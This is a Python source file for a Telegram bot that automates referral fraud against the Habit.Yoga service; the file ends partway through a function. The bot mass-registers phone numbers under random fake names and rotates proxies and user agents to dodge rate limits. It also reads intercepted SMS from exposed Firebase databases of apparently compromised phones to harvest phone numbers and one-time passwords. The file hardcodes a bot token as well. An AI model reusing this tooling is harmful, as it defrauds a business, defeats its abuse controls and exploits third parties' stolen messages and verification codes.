#!/usr/bin/env python3
"""
Habit.Yoga Refer Bot — v3.5 (Mix Proxy Support)
• Manual: phone → OTP → success
• Auto:   Firebase → 1-by-1 refer with 3s gap → success cards
• Proxy:  bulk add (HTTP, HTTPS, SOCKS4, SOCKS5) with auto-rotation
• Ref:    per-user saved code
"""

import os, re, json, uuid, random, asyncio, logging, time, warnings, base64, io
try:
    import ijson
except ImportError:
    ijson = None  # pip install ijson
from collections import Counter
from dataclasses import dataclass, field
from typing import Optional, Tuple, List, Dict, Any, Set

import aiohttp
from aiohttp_socks import ProxyConnector
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    ReplyKeyboardMarkup, KeyboardButton,
)
from telegram.ext import (
    Application, CommandHandler, ConversationHandler, ApplicationHandlerStop,
    MessageHandler, CallbackQueryHandler, filters, ContextTypes,
)

warnings.filterwarnings("ignore")
logging.basicConfig(format="%(asctime)s - %(levelname)s - %(message)s", level=logging.WARNING)
for n in ["httpx", "aiohttp", "telegram"]:
    logging.getLogger(n).setLevel(logging.WARNING)
log = logging.getLogger("habit")

_BOLD_MAP = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    "𝗔𝗕𝗖𝗗𝗘𝗙𝗚𝗛𝗜𝗝𝗞𝗟𝗠𝗡𝗢𝗣𝗤𝗥𝗦𝗧𝗨𝗩𝗪𝗫𝗬𝗭𝗮𝗯𝗰𝗱𝗲𝗳𝗴𝗵𝗶𝗷𝗸𝗹𝗺𝗻𝗼𝗽𝗾𝗿𝘀𝘁𝘂𝘃𝘄𝘅𝘆𝘇𝟬𝟭𝟮𝟯𝟰𝟱𝟲𝟳𝟴𝟵",
)
def B(text: str) -> str:
    """Mathematical bold (𝗡𝗘𝗪 style)."""
    return str(text).translate(_BOLD_MAP)

DIV = "━━━━━━━━━━━━━━━━━━"

# ══════════════════════════════════════════════════════════════════════
# CONFIG
# ══════════════════════════════════════════════════════════════════════
BOT_TOKEN     = "9096659476:AAFbWs74H3lWCAY0pdopJLxFhkbw0vewlc8"

# YAHAN USERS KI TELEGRAM ID DAALEIN
# Empty list = sab users allowed. IDs daalo to sirf unko allow.
ALLOWED_USERS = []
ADMIN_IDS = [8699325851]

BOT_ENABLED = True
AUTH_FILE = "auth_users.json"       # approved / pending
STATS_FILE = "refer_stats.json"     # uid -> {name, refs, username}


MAX_CONCURRENT_AUTO_USERS = 20
DEFAULT_REF   = "aadhyacd3ed39e"
MAX_TRIES     = 6
PROXY_TIMEOUT = 8
PROXY_COOLDOWN = 120
CONFIG_FILE   = "bot_config.json"
PROXIES_FILE  = "proxies.json"
SUCCESS_FILE  = "success_numbers.txt"  # one 10-digit number per line
SUCCESS_FILE_JSON = "success_numbers.json"  # legacy load only
REFER_GAP_MIN = 1
REFER_GAP_MAX = 3
REFER_GAP_SECONDS = 3

REG_URL    = "https://auth-service.habuild.in/public/user/v1/register-user"
LOGIN_URL  = "https://auth-service.habuild.in/public/auth/v1/login"
VERIFY_URL = "https://auth-service.habuild.in/public/auth/v1/verify-otp"

FIRST_NAMES = ['Arjun','Aryan','Rohan','Vihaan','Shaurya','Advik','Kabir','Dhruv',
               'Krishna','Aadhya','Ananya','Diya','Ishita','Kiara','Myra','Navya',
               'Aarav','Ishaan','Kajal','Neha','Rahul','Vikram','Sneha','Pooja','Karan']
LAST_NAMES  = ['Sharma','Verma','Gupta','Patil','Deshmukh','Singh','Kumar','Mishra',
               'Joshi','Chauhan','Rajput','Yadav','Rathore','Mehta','Reddy','Nair']
USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 12; SM-A125F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Redmi Note 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
]

FIREBASE_KEY = ""
OTP_POLL_INTERVAL = 0.8
OTP_TIMEOUT_SECONDS = 10
FB_REQUEST_TIMEOUT = 8
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.5
FB_DEEP_SCAN_MAX_DEPTH = 4
FB_DEEP_SCAN_MAX_NODES = 5000
FB_DEEP_SCAN_MAX_BYTES = 6 * 1024 * 1024
FB_CLIENTS_MAX_BYTES = 4 * 1024 * 1024
FB_MESSAGES_PER_CLIENT_LIMIT = 20
AUTO_WORKERS = 1

_http_session: Optional[aiohttp.ClientSession] = None
user_configs: Dict = {}

# ══════════════════════════════════════════════════════════════════════
# CONFIG IO
# ══════════════════════════════════════════════════════════════════════
def load_config():
    global user_configs
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE) as f: user_configs = json.load(f)
        except Exception: user_configs = {}

def save_config():
    try:
        with open(CONFIG_FILE, "w") as f: json.dump(user_configs, f, indent=4)
    except Exception: pass

def get_user_ref(uid):
    return user_configs.get(str(uid), {}).get("ref_code", DEFAULT_REF)

def get_user_workers(uid) -> int:
    try:
        n = int(user_configs.get(str(uid), {}).get("workers", AUTO_WORKERS))
    except Exception:
        n = AUTO_WORKERS
    return max(1, min(5, n))

def get_user_gap(uid) -> int:
    try:
        n = int(user_configs.get(str(uid), {}).get("gap", REFER_GAP_SECONDS))
    except Exception:
        n = REFER_GAP_SECONDS
    return max(1, min(30, n))

def set_user_cfg(uid, **kwargs):
    su = str(uid)
    if su not in user_configs:
        user_configs[su] = {}
    user_configs[su].update(kwargs)
    save_config()

# ══════════════════════════════════════════════════════════════════════
# SUCCESS NUMBERS (skip already done — save IP waste)
# ══════════════════════════════════════════════════════════════════════
_success_phones = set()
_success_lock = None  # set later if needed

def _norm_phone10(phone: str) -> str:
    p = re.sub(r"\D", "", str(phone or ""))
    if len(p) == 12 and p.startswith("91"):
        p = p[2:]
    if len(p) == 11 and p.startswith("0"):
        p = p[1:]
    return p if len(p) == 10 and p[0] in "6789" else ""


def load_success_phones():
    """Load done numbers from success_numbers.txt (+ legacy json if present)."""
    global _success_phones
    _success_phones = set()
    # primary: txt one number per line
    if os.path.exists(SUCCESS_FILE):
        try:
            with open(SUCCESS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    p = _norm_phone10(line.strip())
                    if p:
                        _success_phones.add(p)
        except Exception as e:
            log.warning(f"success txt load: {e}")
    # legacy json
    if os.path.exists(SUCCESS_FILE_JSON):
        try:
            with open(SUCCESS_FILE_JSON) as f:
                data = json.load(f)
            if isinstance(data, list):
                for x in data:
                    p = _norm_phone10(x)
                    if p:
                        _success_phones.add(p)
            elif isinstance(data, dict):
                for x in data.get("phones", []):
                    p = _norm_phone10(x)
                    if p:
                        _success_phones.add(p)
        except Exception as e:
            log.warning(f"success json load: {e}")
    log.info(f"Loaded {len(_success_phones)} success numbers")


def save_success_phones():
    """Rewrite full txt (sorted)."""
    try:
        with open(SUCCESS_FILE, "w", encoding="utf-8") as f:
            for p in sorted(_success_phones):
                f.write(p + "\n")
    except Exception as e:
        log.warning(f"success save: {e}")


def is_done_phone(phone: str) -> bool:
    p = _norm_phone10(phone)
    return bool(p) and p in _success_phones


def mark_done_phone(phone: str):
    """Append to success_numbers.txt and memory set — skip next time in process."""
    p = _norm_phone10(phone)
    if not p or p in _success_phones:
        return
    _success_phones.add(p)
    try:
        with open(SUCCESS_FILE, "a", encoding="utf-8") as f:
            f.write(p + "\n")
    except Exception:
        save_success_phones()


# ══════════════════════════════════════════════════════════════════════
# PROXY POOL
# ══════════════════════════════════════════════════════════════════════
class ProxyPool:
    def __init__(self, uid: int = 0):
        self.uid = uid
        self.items: List[Tuple[str, Optional[aiohttp.BasicAuth]]] = []
        self.bad: Dict[str, float] = {}
        self._lock = asyncio.Lock()
        self._idx = 0

    def add(self, url, auth=None) -> bool:
        for u, a in self.items:
            if u == url:
                if a is None and auth is None:
                    return False
                if a and auth and a.login == auth.login and a.password == auth.password:
                    return False
        self.items.append((url, auth))
        return True

    def clear(self):
        self.items = []
        self.bad = {}

    def count_good(self) -> int:
        now = time.time()
        return sum(1 for u, _ in self.items if self.bad.get(u, 0) <= now)

    async def next(self):
        async with self._lock:
            if not self.items:
                return None, None
            now = time.time()
            self.bad = {u: t for u, t in self.bad.items() if t > now}
            good = [(u, a) for (u, a) in self.items if u not in self.bad]
            if not good:
                self.bad.clear()
                good = self.items[:]
            if not good:
                return None, None
            choice = good[self._idx % len(good)]
            self._idx += 1
            return choice

    def mark_bad(self, url):
        if url:
            self.bad[url] = time.time() + PROXY_COOLDOWN


# Per-user pools — ek user dusre ka proxy/process nahi chhedega
USER_POOLS: Dict[int, ProxyPool] = {}
_pools_lock = asyncio.Lock() if False else None  # created at runtime carefully


def get_pool(uid: int) -> ProxyPool:
    uid = int(uid)
    pool = USER_POOLS.get(uid)
    if pool is None:
        pool = ProxyPool(uid=uid)
        USER_POOLS[uid] = pool
        _load_user_proxies(uid, pool)
    return pool


def _user_proxy_path(uid: int) -> str:
    d = os.path.join(os.path.dirname(PROXIES_FILE) or ".", "user_proxies")
    try:
        os.makedirs(d, exist_ok=True)
    except OSError:
        pass
    return os.path.join(d, f"{int(uid)}.json")


def _load_user_proxies(uid: int, pool: ProxyPool):
    path = _user_proxy_path(uid)
    if not os.path.exists(path):
        return
    try:
        with open(path) as f:
            data = json.load(f)
        for e in data:
            url = e.get("url")
            if not url:
                continue
            ad = e.get("auth")
            auth = aiohttp.BasicAuth(ad["login"], ad["password"]) if ad else None
            pool.items.append((url, auth))
    except Exception as e:
        log.warning(f"user proxy load {uid}: {e}")


def save_user_proxies(uid: int):
    pool = get_pool(uid)
    data = []
    for url, auth in pool.items:
        e = {"url": url}
        if auth:
            e["auth"] = {"login": auth.login, "password": auth.password}
        data.append(e)
    try:
        with open(_user_proxy_path(uid), "w") as f:
            json.dump(data, f, indent=2)
    except Exception:
        pass


def load_saved_proxies():
    """Legacy global proxies.json → migrate into nothing; per-user files load on demand."""
    # optional: if old global file exists, leave it (not auto-shared)
    if os.path.exists(PROXIES_FILE):
        log.info("Note: global proxies.json ignored — each user has own proxies in user_proxies/")


def save_proxies():
    """Deprecated no-op — use save_user_proxies(uid)."""
    pass


def is_admin(uid: int) -> bool:
    return int(uid) in ADMIN_IDS


def _load_auth() -> dict:
    if not os.path.exists(AUTH_FILE):
        return {"approved": [], "pending": {}}
    try:
        with open(AUTH_FILE) as f:
            d = json.load(f)
        if not isinstance(d, dict):
            return {"approved": [], "pending": {}}
        d.setdefault("approved", [])
        d.setdefault("pending", {})
        return d
    except Exception:
        return {"approved": [], "pending": {}}


def _save_auth(d: dict):
    try:
        with open(AUTH_FILE, "w") as f:
            json.dump(d, f, indent=2)
    except Exception:
        pass


def is_approved(uid: int) -> bool:
    if is_admin(uid):
        return True
    d = _load_auth()
    return str(uid) in [str(x) for x in d.get("approved", [])]


def is_pending(uid: int) -> bool:
    d = _load_auth()
    return str(uid) in (d.get("pending") or {})


def request_access(uid: int, name: str, username: str) -> bool:
    """Add pending request. Returns True if newly added."""
    d = _load_auth()
    su = str(uid)
    if su in [str(x) for x in d.get("approved", [])]:
        return False
    if su in (d.get("pending") or {}):
        return False
    d.setdefault("pending", {})[su] = {
        "name": name or "",
        "username": username or "",
        "at": time.strftime("%Y-%m-%d %H:%M:%S"),
    }
    _save_auth(d)
    return True


def approve_user(uid: int) -> bool:
    d = _load_auth()
    su = str(uid)
    d.get("pending", {}).pop(su, None)
    ap = [str(x) for x in d.get("approved", [])]
    if su not in ap:
        ap.append(su)
    d["approved"] = ap
    _save_auth(d)
    return True


def revoke_user(uid: int) -> bool:
    d = _load_auth()
    su = str(uid)
    d["approved"] = [x for x in d.get("approved", []) if str(x) != su]
    d.get("pending", {}).pop(su, None)
    _save_auth(d)
    return True


def is_allowed(uid: int) -> bool:
    """Admins always. Others need approval + bot ON."""
    global BOT_ENABLED
    if is_admin(uid):
        return True
    if not BOT_ENABLED:
        return False
    if ALLOWED_USERS:
        return int(uid) in ALLOWED_USERS and is_approved(uid)
    return is_approved(uid)


def _load_ref_stats() -> dict:
    if not os.path.exists(STATS_FILE):
        return {}
    try:
        with open(STATS_FILE) as f:
            d = json.load(f)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _save_ref_stats(d: dict):
    try:
        with open(STATS_FILE, "w") as f:
            json.dump(d, f, indent=2)
    except Exception:
        pass


def bump_refer(uid: int, name: str = "", username: str = "", n: int = 1):
    d = _load_ref_stats()
    su = str(uid)
    e = d.get(su) or {"refs": 0, "name": "", "username": ""}
    e["refs"] = int(e.get("refs") or 0) + n
    if name:
        e["name"] = name
    if username:
        e["username"] = username
    d[su] = e
    _save_ref_stats(d)


def leaderboard(limit: int = 15) -> list:
    d = _load_ref_stats()
    rows = []
    for uid, e in d.items():
        rows.append((int(e.get("refs") or 0), uid, e.get("name") or "", e.get("username") or ""))
    rows.sort(key=lambda x: (-x[0], x[1]))
    return rows[:limit]


def parse_proxy_line(line: str):
    """Accept many common proxy formats → (url, BasicAuth|None)"""
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    line = line.replace(" ", "")

    # scheme://user:pass@host:port
    m = re.match(r'^((?:https?|socks[45])://)([^:/\s]+):([^@/\s]+)@([^:/\s]+):(\d+)$', line, re.I)
    if m:
        sch, u, pw, h, port = m.groups()
        sch = sch.lower()
        if sch.startswith("socks"):
            return f"{sch}{u}:{pw}@{h}:{port}", None
        return f"{sch}{h}:{port}", aiohttp.BasicAuth(u, pw)

    # scheme://host:port
    m = re.match(r'^((?:https?|socks[45])://)([^:/\s]+):(\d+)$', line, re.I)
    if m:
        sch, h, port = m.groups()
        return f"{sch.lower()}{h}:{port}", None

    # user:pass@host:port
    m = re.match(r'^([^:/\s]+):([^@/\s]+)@([^:/\s]+):(\d+)$', line)
    if m:
        u, pw, h, port = m.groups()
        return f"http://{h}:{port}", aiohttp.BasicAuth(u, pw)

    # host:port:user:pass
    m = re.match(r'^([\w.\-]+):(\d+):([^:]+):(.+)$', line)
    if m:
        h, port, u, pw = m.groups()
        return f"http://{h}:{port}", aiohttp.BasicAuth(u, pw)

    # user:pass:host:port
    m = re.match(r'^([^:/\s]+):([^:/\s]+):([\w.\-]+):(\d+)$', line)
    if m:
        u, pw, h, port = m.groups()
        # if group3 looks like host (has letter or is IP)
        if any(c.isalpha() for c in h) or h.count('.') == 3:
            return f"http://{h}:{port}", aiohttp.BasicAuth(u, pw)

    # host:port
    m = re.match(r'^([\w.\-]+):(\d+)$', line)
    if m:
        h, port = m.groups()
        return f"http://{h}:{port}", None
    return None

async def validate_proxy(url, auth, timeout=5) -> Optional[str]:
    """Return public IP if proxy works, else None. Fast dual-endpoint check."""
    if not url:
        return None
    test_urls = (
        "https://api.ipify.org?format=json",
        "https://httpbin.org/ip",
    )

    async def _read_ip(session, test_url, **kw):
        try:
            async with session.get(test_url, timeout=aiohttp.ClientTimeout(total=timeout), **kw) as r:
                if r.status != 200:
                    return None
                d = await r.json(content_type=None)
                if not isinstance(d, dict):
                    return None
                return d.get("ip") or d.get("origin")
        except Exception:
            return None

    if url.startswith("socks"):
        try:
            connector = ProxyConnector.from_url(url)
            async with aiohttp.ClientSession(connector=connector) as session:
                for tu in test_urls:
                    ip = await _read_ip(session, tu)
                    if ip:
                        return str(ip).split(",")[0].strip()
        except Exception:
            return None
        return None

    if _http_session is None or _http_session.closed:
        return None
    kw = {"proxy": url}
    if auth:
        kw["proxy_auth"] = auth
    for tu in test_urls:
        ip = await _read_ip(_http_session, tu, **kw)
        if ip:
            return str(ip).split(",")[0].strip()
    return None

# ══════════════════════════════════════════════════════════════════════
# HTTP
# ══════════════════════════════════════════════════════════════════════
def get_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Connection": "close",
    }

_last_proxy_meta = {"url": None, "ip": None}  # last proxy that completed a request

async def post_json(url, payload, tries=MAX_TRIES, uid: int = 0):
    global _last_proxy_meta
    last = (0, None, "No attempt")
    pool = get_pool(uid) if uid else get_pool(0)
    for attempt in range(tries):
        proxy, auth = await pool.next()
        is_socks = proxy and proxy.startswith("socks")
        
        try:
            if is_socks:
                # SOCKS Proxy Logic
                connector = ProxyConnector.from_url(proxy)
                async with aiohttp.ClientSession(connector=connector) as session:
                    async with session.post(url, json=payload, headers=get_headers(),
                                            timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
                        if r.status in (429, 403) or r.status >= 500:
                            if proxy: pool.mark_bad(proxy)
                            last = (r.status, None, f"HTTP {r.status}")
                            await asyncio.sleep(random.uniform(0.15, 0.45))
                            continue
                        try: data = await r.json(content_type=None)
                        except Exception: data = None
                        _last_proxy_meta = {"url": proxy, "ip": None}
                        return r.status, data, ""
            else:
                # HTTP/HTTPS Proxy Logic
                kw = {}
                if proxy:
                    kw["proxy"] = proxy
                    if auth: kw["proxy_auth"] = auth
                async with _http_session.post(url, json=payload, headers=get_headers(),
                                               timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT),
                                               **kw) as r:
                    if r.status in (429, 403) or r.status >= 500:
                        if proxy: pool.mark_bad(proxy)
                        last = (r.status, None, f"HTTP {r.status}")
                        await asyncio.sleep(random.uniform(0.15, 0.45))
                        continue
                    try: data = await r.json(content_type=None)
                    except Exception: data = None
                    _last_proxy_meta = {"url": proxy, "ip": None}
                    return r.status, data, ""
                    
        except (asyncio.TimeoutError, aiohttp.ClientError, Exception) as e:
            if proxy: pool.mark_bad(proxy)
            last = (0, None, f"{type(e).__name__}: {str(e)[:80]}")
            await asyncio.sleep(random.uniform(0.15, 0.45))
    return last

# ══════════════════════════════════════════════════════════════════════
# HABIT.YOGA API
# ══════════════════════════════════════════════════════════════════════
async def api_register(phone_full, name, device_id, session_id, ref_code, uid: int = 0):
    return await post_json(REG_URL, {
        "name": name, "phoneNumber": phone_full, "referredBy": ref_code,
        "sourceData": {"type": "Referral", "refererurl": "", "timezone": "Asia/Kolkata"},
        "experimentMetaInfo": {"deviceId": device_id, "sessionId": session_id},
    }, uid=uid)

async def api_send_otp(phone_full, device_id, session_id, uid: int = 0):
    status, res, err = await post_json(LOGIN_URL, {
        "method": "phone_otp", "otpChannel": "sms", "phoneNumber": phone_full,
        "sourceData": {"type": "portal", "utm_source": "whatsapp"},
        "experimentMetaInfo": {"deviceId": device_id, "sessionId": str(uuid.uuid4())},
        "registerUser": False,
    }, uid=uid)
    if status in (429, 403, 0) or res is None:
        return None, f"Proxy/Network: {err or status}"
    msg = res.get("message", "Unknown")
    if "block" in msg.lower() or "limit" in msg.lower() or "already" in msg.lower():
        return None, f"Server: {msg}"
    if msg == "OTP sent to your phone":
        return res.get("data", {}).get("refrence_code"), None
    return None, f"Habit.Yoga: {msg}"

async def api_verify(phone_full, otp_ref, otp, device_id, uid: int = 0):
    return await post_json(VERIFY_URL, {
        "phone": phone_full, "reference_code": otp_ref, "otp": otp,
        "experimentMetaInfo": {"deviceId": device_id, "sessionId": str(uuid.uuid4())},
        "registerUser": False,
    }, uid=uid)

# ══════════════════════════════════════════════════════════════════════
# FIREBASE FUNCTIONS (Same as before, omitting for brevity, assume same)
# ══════════════════════════════════════════════════════════════════════
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str): return None
        u = url.strip()
        if "?s=" in u:
            try:
                s = u.split("?s=")[1].split("&")[0]
                s += "=" * ((4 - len(s) % 4) % 4)
                decoded = base64.b64decode(s).decode("utf-8", errors="ignore")
                if decoded.startswith("{"):
                    j = json.loads(decoded)
                    u = j.get("url") or j.get("firebase") or u
                else:
                    u = decoded.split("|")[0].strip()
            except Exception:
                return None
        if not u.startswith("http"): return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u: return None
        u = u.strip().rstrip("/")
        while u.endswith(".json"): u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None

def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    try:
        base = base_url.strip().rstrip("/")
        p = (path or "").strip().strip("/")
        q = (query or "").strip().lstrip("?")
        url = f"{base}/{p}/.json" if p else f"{base}/.json"
        if q: url += f"?{q}"
        return url
    except Exception:
        return f"{base_url.rstrip('/')}/.json"

FBStatus = type("FBStatus", (), {
    "SUCCESS": "SUCCESS", "ACCESS_DENIED": "ACCESS_DENIED", "NOT_FOUND": "NOT_FOUND",
    "TIMEOUT": "TIMEOUT", "CONNECTION_ERROR": "CONNECTION_ERROR",
    "INVALID_JSON": "INVALID_JSON", "EMPTY_DATA": "EMPTY_DATA",
    "INVALID_STRUCTURE": "INVALID_STRUCTURE", "HTTP_ERROR": "HTTP_ERROR",
    "TOO_LARGE": "TOO_LARGE", "OTHER_ERROR": "OTHER_ERROR",
})

async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                       max_bytes=FB_DEEP_SCAN_MAX_BYTES, retries=FB_RETRY_MAX):
    started = time.time(); last_err = ""; attempt = 0
    while attempt <= retries:
        attempt += 1
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413: return None, FBStatus.TOO_LARGE, "HTTP 413", time.time()-started
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, FBStatus.TOO_LARGE, f"size {cl}", time.time()-started
                body_bytes = b""
                try:
                    async for chunk in resp.content.iter_chunked(8192):
                        body_bytes += chunk
                        if len(body_bytes) > max_bytes:
                            return None, FBStatus.TOO_LARGE, "too large", time.time()-started
                except Exception as e:
                    return None, FBStatus.CONNECTION_ERROR, f"read: {e}", time.time()-started
                text = body_bytes.decode("utf-8", errors="ignore").strip()
                if status in (401, 403): return None, FBStatus.ACCESS_DENIED, f"HTTP {status}", time.time()-started
                if status == 404: return None, FBStatus.NOT_FOUND, "HTTP 404", time.time()-started
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.TIMEOUT, last_err, time.time()-started
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt <= retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
                    return None, FBStatus.HTTP_ERROR, last_err, time.time()-started
                if status >= 400: return None, FBStatus.HTTP_ERROR, f"HTTP {status}", time.time()-started
                if not text or text == "null": return None, FBStatus.EMPTY_DATA, "null", time.time()-started
                # ijson stream parse (thread) — large Firebase JSON pe event loop free
                def _parse_body(raw: bytes):
                    if ijson is not None:
                        try:
                            return ijson.load(io.BytesIO(raw))
                        except Exception:
                            pass
                    return json.loads(raw.decode("utf-8", errors="ignore"))
                try:
                    data = await asyncio.to_thread(_parse_body, body_bytes)
                except Exception as e:
                    return None, FBStatus.INVALID_JSON, f"json: {e}", time.time()-started
                if data is None: return None, FBStatus.EMPTY_DATA, "null", time.time()-started
                if not isinstance(data, (dict, list, str, int, float, bool)):
                    return None, FBStatus.INVALID_STRUCTURE, f"{type(data).__name__}", time.time()-started
                return data, FBStatus.SUCCESS, "", time.time()-started
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.TIMEOUT, last_err, time.time()-started
        except aiohttp.ClientError as e:
            last_err = f"client: {e}"
            if attempt <= retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt); continue
            return None, FBStatus.CONNECTION_ERROR, last_err, time.time()-started
        except asyncio.CancelledError:
            raise
        except Exception as e:
            return None, FBStatus.OTHER_ERROR, f"{type(e).__name__}: {e}", time.time()-started
    return None, FBStatus.OTHER_ERROR, last_err or "retries", time.time()-started

class DeepScanResult:
    def __init__(self, url):
        self.url = url; self.root_status = FBStatus.OTHER_ERROR
        self.deep_status = FBStatus.OTHER_ERROR; self.mode = "root"
        self.paths_scanned = 0; self.nodes_found = 0; self.relevant_nodes = 0
        self.devices_found = 0; self.messages_found = 0
        self.total_clients_seen = 0; self.online_clients_seen = 0
        self.errors: List[str] = []; self.scan_time = 0.0
        self.relevant_paths: Set[str] = set()

_RELEVANT_KEYS = {"clients","devices","messages","sms","sims","mobno",
                   "phonenumber","phone","status","sender","body","text",
                   "deviceid","device_id","user","users"}

def _is_relevant_key(k): return str(k).lower() in _RELEVANT_KEYS

def _walk_relevant(data, path, result, depth, max_depth, budget):
    try:
        if budget["nodes"] <= 0 or depth > max_depth: return
        budget["nodes"] -= 1
        if data is None: return
        if isinstance(data, dict):
            for k, v in data.items():
                if budget["nodes"] <= 0: return
                if _is_relevant_key(k):
                    result.relevant_nodes += 1
                    result.relevant_paths.add(f"{path}/{k}".strip("/"))
                    if str(k).lower() in ("devices","clients") and isinstance(v, (dict, list)):
                        result.devices_found += len(v)
                    if str(k).lower() in ("messages","sms") and isinstance(v, (dict, list)):
                        result.messages_found += len(v)
                if isinstance(v, (dict, list)):
                    _walk_relevant(v, f"{path}/{k}".strip("/"), result, depth+1, max_depth, budget)
        elif isinstance(data, list):
            for i, item in enumerate(data[:500]):
                if budget["nodes"] <= 0: return
                if isinstance(item, (dict, list)):
                    _walk_relevant(item, f"{path}[{i}]", result, depth+1, max_depth, budget)
    except Exception as e:
        result.errors.append(f"{path}: {type(e).__name__}: {e}")

def _get_device_name(info, cid):
    if not isinstance(info, dict): return cid
    for k in ("modelName","model","deviceName"):
        v = info.get(k)
        if v and str(v).strip() and str(v) != "-": return str(v).strip()
    return cid

def _get_mob_no(info):
    if not isinstance(info, dict): return ""
    raw = (info.get("mobNo") or info.get("mob_no") or info.get("mobile")
           or info.get("phoneNumber") or info.get("phone") or "")
    if not raw: return ""
    d = re.sub(r"\D", "", str(raw))
    if len(d) == 12 and d.startswith("91"): d = d[2:]
    elif len(d) == 11 and d.startswith("0"): d = d[1:]
    if len(d) == 10 and d[0] in "6789": return d
    return ""

_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'(?:phone|mobile|number)[\s:]*([6-9]\d{9})', re.I),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
]

def extract_phone_from_messages(device_messages):
    try:
        if not isinstance(device_messages, dict): return None
        counts = Counter()
        for msg in device_messages.values():
            if not isinstance(msg, dict): continue
            text = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r'\D', '', num)
                    if len(d) == 10 and d[0] in '6789': counts[d] += 1
                    elif len(d) == 12 and d.startswith('91') and d[2] in '6789': counts[d[2:]] += 1
        if not counts: return None
        return counts.most_common(1)[0][0]
    except Exception:
        return None

HABIT_OTP_PATTERNS = [
    r'\b(\d{6})\b',
    r'OTP[:\s]*(\d{6})',
    r'(\d{6})\s+is your',
    r'your OTP is[:\s]*(\d{6})',
    r'code[:\s]*(\d{6})',
    r'verification[:\s]*(\d{6})',
    r'HABIT[:\s]*(\d{6})',
    r'HABUILD[:\s]*(\d{6})',
    r'Use (\d{6})',
]

def extract_otp_from_messages(device_messages, trigger_time_ms):
    try:
        if not isinstance(device_messages, dict): return None
        for msg_id in reversed(list(device_messages.keys())):
            msg_data = device_messages[msg_id]
            if not isinstance(msg_data, dict): continue
            try:
                ts = int(msg_id)
                if ts < (trigger_time_ms - 30000): continue
            except (ValueError, TypeError): pass
            body = str(msg_data.get("body") or msg_data.get("message") or msg_data.get("text") or "")
            sender = str(msg_data.get("sender", "")).upper()
            is_habit = ("HABIT" in sender or "HABUILD" in sender or
                        "HABIT" in body.upper() or "HABUILD" in body.upper() or
                        "YOGA" in body.upper())
            for pat in HABIT_OTP_PATTERNS:
                m = re.search(pat, body, re.I)
                if m:
                    otp = m.group(1)
                    if len(otp) in (4, 6) and otp.isdigit():
                        if is_habit: return otp
            if is_habit:
                for pat in HABIT_OTP_PATTERNS[:3]:
                    m = re.search(pat, body, re.I)
                    if m:
                        otp = m.group(1)
                        if len(otp) in (4, 6) and otp.isdigit(): return otp
        return None
    except Exception:
        return None

async def _filter_online_clients(clients_node, messages_node, base_url, session, result):
    result.total_clients_seen = len(clients_node)
    online_clients = []
    for cid, info in clients_node.items():
        if not isinstance(info, dict): continue
        if not info.get("status", False): continue
        online_clients.append((cid, info))
    result.online_clients_seen = len(online_clients)

    online_devices: Dict[str, Dict] = {}

    async def _process(cid, info):
        try:
            name = _get_device_name(info, cid)
            phone = _get_mob_no(info)
            msgs = {}
            if not phone:
                try:
                    m_data = None
                    if isinstance(messages_node, dict): m_data = messages_node.get(cid)
                    if not isinstance(m_data, dict):
                        q = f'orderBy="$key"&limitToLast={FB_MESSAGES_PER_CLIENT_LIMIT}'
                        if FIREBASE_KEY: q += f'&auth={FIREBASE_KEY}'
                        msg_url = build_fb_endpoint(base_url, f"messages/{cid}", query=q)
                        fetched, st, _, _ = await fb_get_json(session, msg_url,
                                                                max_bytes=FB_CLIENTS_MAX_BYTES, retries=1)
                        m_data = fetched if (st == FBStatus.SUCCESS and isinstance(fetched, dict)) else {}
                    if isinstance(m_data, dict) and m_data:
                        msgs = m_data
                        result.messages_found += len(m_data)
                        ext = extract_phone_from_messages(m_data)
                        if ext: phone = ext
